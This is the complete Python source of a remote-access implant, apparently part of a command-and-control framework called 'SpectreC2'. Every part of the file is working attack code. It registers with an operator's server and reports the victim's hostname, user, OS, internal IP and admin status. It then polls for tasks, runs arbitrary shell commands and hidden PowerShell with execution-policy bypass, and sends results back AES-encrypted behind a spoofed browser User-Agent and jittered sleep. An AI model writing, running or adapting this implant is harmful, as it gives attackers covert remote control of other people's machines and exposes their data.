#!/usr/bin/env python3
"""
SpectreC2 — Python implant (standalone, single-file)
Usage: python beacon.py <server_url> <key_b64> [--sleep 5] [--jitter 0.3]
"""
import json
import os
import sys
import time
import uuid
import random
import platform
import subprocess
import socket
import base64
import hashlib
import hmac as hmac_mod
from urllib.request import Request, urlopen
from urllib.error import URLError

HAS_AES = False
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    HAS_AES = True
except ImportError:
    pass

KEY_SIZE = 32
NONCE_SIZE = 12


class BeaconCrypto:
    def __init__(self, key: bytes):
        self.key = key

    def encrypt(self, data: bytes) -> bytes:
        if HAS_AES:
            aes = AESGCM(self.key)
            nonce = os.urandom(NONCE_SIZE)
            return nonce + aes.encrypt(nonce, data, b"")
        return data

    def decrypt(self, data: bytes) -> bytes:
        if HAS_AES:
            aes = AESGCM(self.key)
            return aes.decrypt(data[:NONCE_SIZE], data[NONCE_SIZE:], b"")
        return data

    def encrypt_str(self, s: str) -> str:
        return base64.b64encode(self.encrypt(s.encode())).decode()

    def decrypt_str(self, s: str) -> str:
        return self.decrypt(base64.b64decode(s)).decode()


class Beacon:
    def __init__(self, server_url: str, key_b64: str,
                 sleep_min: int = 5, jitter: float = 0.3):
        self.server = server_url.rstrip("/")
        key = base64.b64decode(key_b64)
        self.crypto = BeaconCrypto(key)
        self.id = f"{socket.gethostname()}-{uuid.uuid4().hex[:6]}"
        self.sleep_min = sleep_min
        self.jitter = jitter
        self.running = True

    def _info(self) -> dict:
        ip = "0.0.0.0"
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
        except Exception:
            pass
        return {
            "id": self.id,
            "hostname": socket.gethostname(),
            "username": os.environ.get("USERNAME", os.environ.get("USER", "?")),
            "os": f"{platform.system()} {platform.release()}",
            "arch": platform.machine(),
            "internal_ip": ip,
            "pid": os.getpid(),
            "integrity": "admin" if (os.name == "nt" and self._is_admin_win()) else "user",
        }

    def _is_admin_win(self) -> bool:
        try:
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin() != 0
        except Exception:
            return False

    def _post(self, endpoint: str, data: dict) -> dict:
        url = f"{self.server}{endpoint}"
        body = json.dumps(data).encode()
        req = Request(url, data=body, headers={
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
        })
        try:
            resp = urlopen(req, timeout=10)
            return json.loads(resp.read().decode())
        except Exception as e:
            return {"error": str(e)}

    def register(self) -> bool:
        info = self._info()
        enc = self.crypto.encrypt_str(json.dumps(info))
        r = self._post("/api/beacon/register", {"data": enc, "id": self.id})
        return r.get("status") == "ok"

    def checkin(self) -> list:
        r = self._post("/api/beacon/checkin", {"id": self.id})
        return r.get("tasks", [])

    def result(self, task_id: str, output: str, error: str = ""):
        self._post("/api/beacon/result", {
            "task_id": task_id, "result": output, "error": error
        })

    def _exec(self, task: dict):
        tid = task["id"]
        cmd = task.get("command", "")
        args = task.get("args", "")

        try:
            if cmd == "shell":
                r = subprocess.run(args, shell=True, capture_output=True,
                                   text=True, timeout=30)
                out = (r.stdout + r.stderr)[:8192] or "(empty)"
            elif cmd == "ps":
                r = subprocess.run("powershell -NoP -NonI -W Hidden -Exec Bypass -C \"" + args + "\"",
                                   shell=True, capture_output=True, text=True, timeout=30) if os.name == "nt" else \
                    subprocess.run([args], shell=True, capture_output=True, text=True, timeout=30)
                out = (r.stdout + r.stderr)[:8192] or "(empty)"
            elif cmd == "sleep":
                parts = args.split()
                if parts:
                    self.sleep_min = max(1, int(parts[0]))
                out = f"sleep set to {self.sleep_min}s"
            elif cmd == "exit":
                out = "beacon exiting"
                self.running = False
            elif cmd == "whoami":
                out = self._info().get("username", "?")
            else:
                out = f"unknown command: {cmd}"
            self.result(tid, out)
        except subprocess.TimeoutExpired:
            self.result(tid, "", "timeout")
        except Exception as e:
            self.result(tid, "", str(e))

    def _sleep(self):
        j = self.sleep_min * self.jitter * random.uniform(-1, 1)
        time.sleep(max(1, self.sleep_min + j))

    def run(self):
        if not self.register():
            print(f"[-] Beacon {self.id}: registration failed")
            return
        print(f"[+] Beacon {self.id} active")

        while self.running:
            try:
                for t in self.checkin():
                    self._exec(t)
            except Exception as e:
                print(f"[-] Checkin error: {e}")
            self._sleep()


def main():
    import argparse
    p = argparse.ArgumentParser(description="SpectreC2 Beacon")
    p.add_argument("server", help="C2 server URL")
    p.add_argument("key", help="Base64 AES key")
    p.add_argument("--sleep", type=int, default=5, help="Sleep seconds")
    p.add_argument("--jitter", type=float, default=0.3)
    args = p.parse_args()

    Beacon(args.server, args.key, args.sleep, args.jitter).run()


if __name__ == "__main__":
    main()
